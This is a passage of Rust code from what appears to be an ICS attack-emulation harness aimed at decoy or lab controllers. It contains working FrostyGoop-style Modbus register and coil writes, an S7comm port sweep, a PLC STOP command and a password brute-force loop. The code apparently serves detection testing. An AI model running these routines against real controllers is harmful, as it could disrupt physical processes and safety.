    Err(format!("{read}: two answers, neither to it"))
}

/// What the writes changed, as `was`, and looked at.  With transaction 3, so
/// that no late answer to the requests before is taken for one of these.
async fn put_the_image_back<W: Wire>(call: &mut Call<'_, W>, step: Duration, was: &Image) -> Result<(), String> {
    let (coils, words) = was;
    write(call, step, (3, UNIT), "FC 0F write coils 0 to 7, as they were", &write_coils(0, coils)).await?;
    write(call, step, (3, UNIT), "FC 10 write registers 0 and 1, as they were", &write_registers(0, words)).await?;
    if image(call, step, 3).await? != *was {
        return Err("coils 0 to 7 or registers 0 and 1 do not read as they were".to_string());
    }
    Ok(())
}

/// FrostyGoop's unit, the transaction in all its connections, and the time
/// from one to the next.
const HEATING: (u16, u8) = (1, 254);
const BETWEEN: Duration = Duration::from_secs(1);

/// T0836-FROSTYGOOP: four requests, each a connection and a part of its own.
async fn frostygoop<L: Line>(run: &Run<'_, L>) {
    let zero = write_register(53882, 0);
    let ten = write_registers(54272, &[1, 2, 3, 4, 5, 6, 7, 8, 9, 10]);
    run.part(IcsService::ModbusTcp, "read 53370", heating_read(run, 53370, 5)).await;
    run.pause(BETWEEN).await;
    run.part(IcsService::ModbusTcp, "read 53760", heating_read(run, 53760, 10)).await;
    run.pause(BETWEEN).await;
    let what = "FC 06 write 0 to register 53882 of unit 254";
    run.part(IcsService::ModbusTcp, "write 53882", heating_write(run, what, &zero, "0 written")).await;
    run.pause(BETWEEN).await;
    let what = "FC 10 write 10 registers at 54272 of unit 254";
    run.part(IcsService::ModbusTcp, "write 54272", heating_write(run, what, &ten, "1 to 10 written")).await;
}

async fn heating_read<L: Line>(run: &Run<'_, L>, first: u16, count: u16) -> Result<String, String> {
    let mut call = run.dial(IcsService::ModbusTcp).await?;
    let what = format!("FC 03 read {count} at {first} of unit 254");
    let words = given(registers(&mut call, run.params.step, HEATING, first, count).await?, &what)?;
    call.end().await;
    let shown: Vec<String> = words.iter().map(u16::to_string).collect();
    Ok(format!("{count} registers read: {}", shown.join(" ")))
}

async fn heating_write<L: Line>(run: &Run<'_, L>, what: &str, pdu: &[u8], done: &str) -> Result<String, String> {
    let mut call = run.dial(IcsService::ModbusTcp).await?;
    write(&mut call, run.params.step, HEATING, what, pdu).await?;
    call.end().await;
    Ok(format!("{done}, confirmed"))
}

/// The attack on the decoy, its Modbus reads; the last connection stays in
/// `left` for the coils.
async fn decoy_reads<'r, L: Line>(
    run: &'r Run<'_, L>,
    left: &mut Option<Call<'r, L::Conn>>,
) -> Result<String, String> {
    let step = run.params.step;
    let mut call = run.dial(IcsService::ModbusTcp).await?;
    let what = "FC 04 read input register 0";
    let answer = ask(&mut call, step, (8448, UNIT), Kind::Read, what, &read_request(0x04, 0, 1)).await?;
    given(parse_words(&answer, 0x04, 1).map_err(|why| format!("{what}: {why}"))?, what)?;
    let what = "FC 2B/0E Read Device Identification";
    let answer = ask(&mut call, step, (17506, UNIT), Kind::Read, what, &device_id(0x01, 0x00)).await?;
    let id = given(parse_device_id(&answer).map_err(|why| format!("{what}: {why}"))?, what)?;
    let device = format!("{} {}", id.object(0).unwrap_or("-").trim_end(), id.object(1).unwrap_or("-").trim_end());
    run.identity(format!("Modbus {device}"));
    given(registers(&mut call, step, (0, UNIT), 0, 1).await?, "register 0")?;
    let (tally, mut call) = sweep(run, call).await?;
    for first in [1, 10, 100] {
        given(registers(&mut call, step, (1, UNIT), first, 100).await?, &format!("100 registers at {first}"))?;
    }
    *left = Some(call);
    Ok(format!("{device} identified; units 1 to 254 asked for register 0: {}; 100 registers read at 1, 10 and 100", tally.shown()))
}

/// Its coils, on the connection the reads left or, when they failed, another.
async fn decoy_coils<'r, L: Line>(run: &'r Run<'_, L>, left: Option<Call<'r, L::Conn>>) -> Result<String, String> {
    let mut call = match left {
        Some(call) => call,
        None => run.dial(IcsService::ModbusTcp).await?,
    };
    for (coil, on) in [(200, true), (1, false), (1, true)] {
        let what = format!("FC 05 write coil {coil} {}", if on { "on" } else { "off" });
        write(&mut call, run.params.step, (1, UNIT), &what, &write_coil(coil, on)).await?;
        run.pause(PAUSE).await;
    }
    call.end().await;
    Ok("coil 200 switched on, coil 1 off and on, each confirmed".to_string())
}

// ---------------------------------------------------------------------------
// S7comm
// ---------------------------------------------------------------------------

/// The controller's names in SZL 0x001C: its type and its station's.
fn names(szl: &Szl) -> String {
    let text = |index: u16, end: usize| {
        let field = szl.record(index).and_then(|record| record.get(2..end));
        field.map(field_text).filter(|text| !text.is_empty()).unwrap_or_else(|| "-".to_string())
    };
    format!("{}, station {}", text(0x0007, 34), text(0x0001, 26))
}

/// The attack on the decoy, its S7comm: what the controller is and its mode.
async fn decoy_s7<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::S7comm).await?;
    let (wire, t) = call.session();
    let mut s7 = S7::open_as_published(wire, t, run.params.step).await?;
    let names = names(&s7.szl_first(0x001C, 0x0000).await?);
    let mode = s7.mode().await?;
    call.end().await;
    Ok(format!("{names}; its mode read: {}", mode.describe()))
}

/// Between two ports of the sweep.
const BETWEEN_PORTS: Duration = Duration::from_millis(50);

/// T0858-POLAND: each of the eight ports opened and closed.  Those that
/// opened are in the result with this end's port, to find them in a
/// firewall's log.
async fn port_sweep<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let (mut open, mut not) = (Vec::new(), Vec::new());
    for port in SWEEP_PORTS {
        let state = run.knock(IcsService::S7comm, port).await?;
        match state.strip_prefix("open") {
            Some(ends) => {
                let from = ends.trim_start_matches(" (").split(" -> ").next().unwrap_or_default();
                let from = if from.is_empty() { String::new() } else { format!(" from {from}") };
                open.push(format!("{port}{from}"));
            }
            None => not.push(format!("{port} {state}")),
        }
        run.pause(BETWEEN_PORTS).await;
    }
    let not = if not.is_empty() { String::new() } else { format!("; not open: {}", not.join(", ")) };
    if open.is_empty() {
        return Err(format!("none of the {} ports opened{not} (a blocking firewall looks the same)", SWEEP_PORTS.len()));
    }
    Ok(format!("{} of {} ports opened: {}{not}", open.len(), SWEEP_PORTS.len(), open.join(", ")))
}

/// T0858-POLAND: the identity, and the STOP.
async fn identity_and_stop<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::S7comm).await?;
    let (wire, t) = call.session();
    let mut s7 = S7::open_as_published(wire, t, run.params.step).await?;
    let names = names(&s7.szl_first(0x001C, 0x0000).await?);
    run.identity(format!("S7 {names}"));
    if let Err(code) = s7.stop().await? {
        return Err(format!("{names} identified; PLC STOP refused: {}", error_text(code)));
    }
    call.end().await;
    Ok(format!("{names} identified; PLC STOP acknowledged"))
}

/// The passwords tried: OTLAB000 to OTLAB059, made up.
const GUESSES: u32 = 60;

/// T1110.001-S7.  ot_lab.py looks at its server in a connection before the
/// first guess; here the guard has decided where the guesses go.
async fn guesses<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut answers = Vec::new();
    for n in 0..GUESSES {
        if n > 0 {
            run.pause(SHORT).await;
        }
        let refused = guess(run, n).await;
        match refused.map_err(|why| format!("{n} of {GUESSES} passwords refused, then {why}"))? {
            0 => return Ok(format!("password {} of {GUESSES} accepted, the {n} before it refused", n + 1)),
            code => answers.push(error_text(code)),
        }
    }
    Ok(format!(
        "{GUESSES} passwords tried, one in each connection, all refused with {}",
        listed(answers.into_iter(), ", ")
    ))
}

/// Password `n` in a connection of its own: the controller's error, 0 for
/// none.
async fn guess<L: Line>(run: &Run<'_, L>, n: u32) -> Result<u16, String> {
    let mut word = *b"OTLAB000";
    for (digit, of) in word[5..].iter_mut().zip([100, 10, 1]) {
        *digit += (n / of % 10) as u8;
    }
    let mut call = run.dial(IcsService::S7comm).await?;
    let (wire, t) = call.session();
    let mut s7 = S7::open_as_published(wire, t, run.params.step).await?;
    let what = format!("password {} of {GUESSES}", n + 1);
    let answer = s7.ask(Kind::Change(StateChange::Password), &what, |r| password(r, &word)).await?;
    let error = ud_for(&answer, 5, 1, &what)?.error;
    call.end().await;
    Ok(error)
}
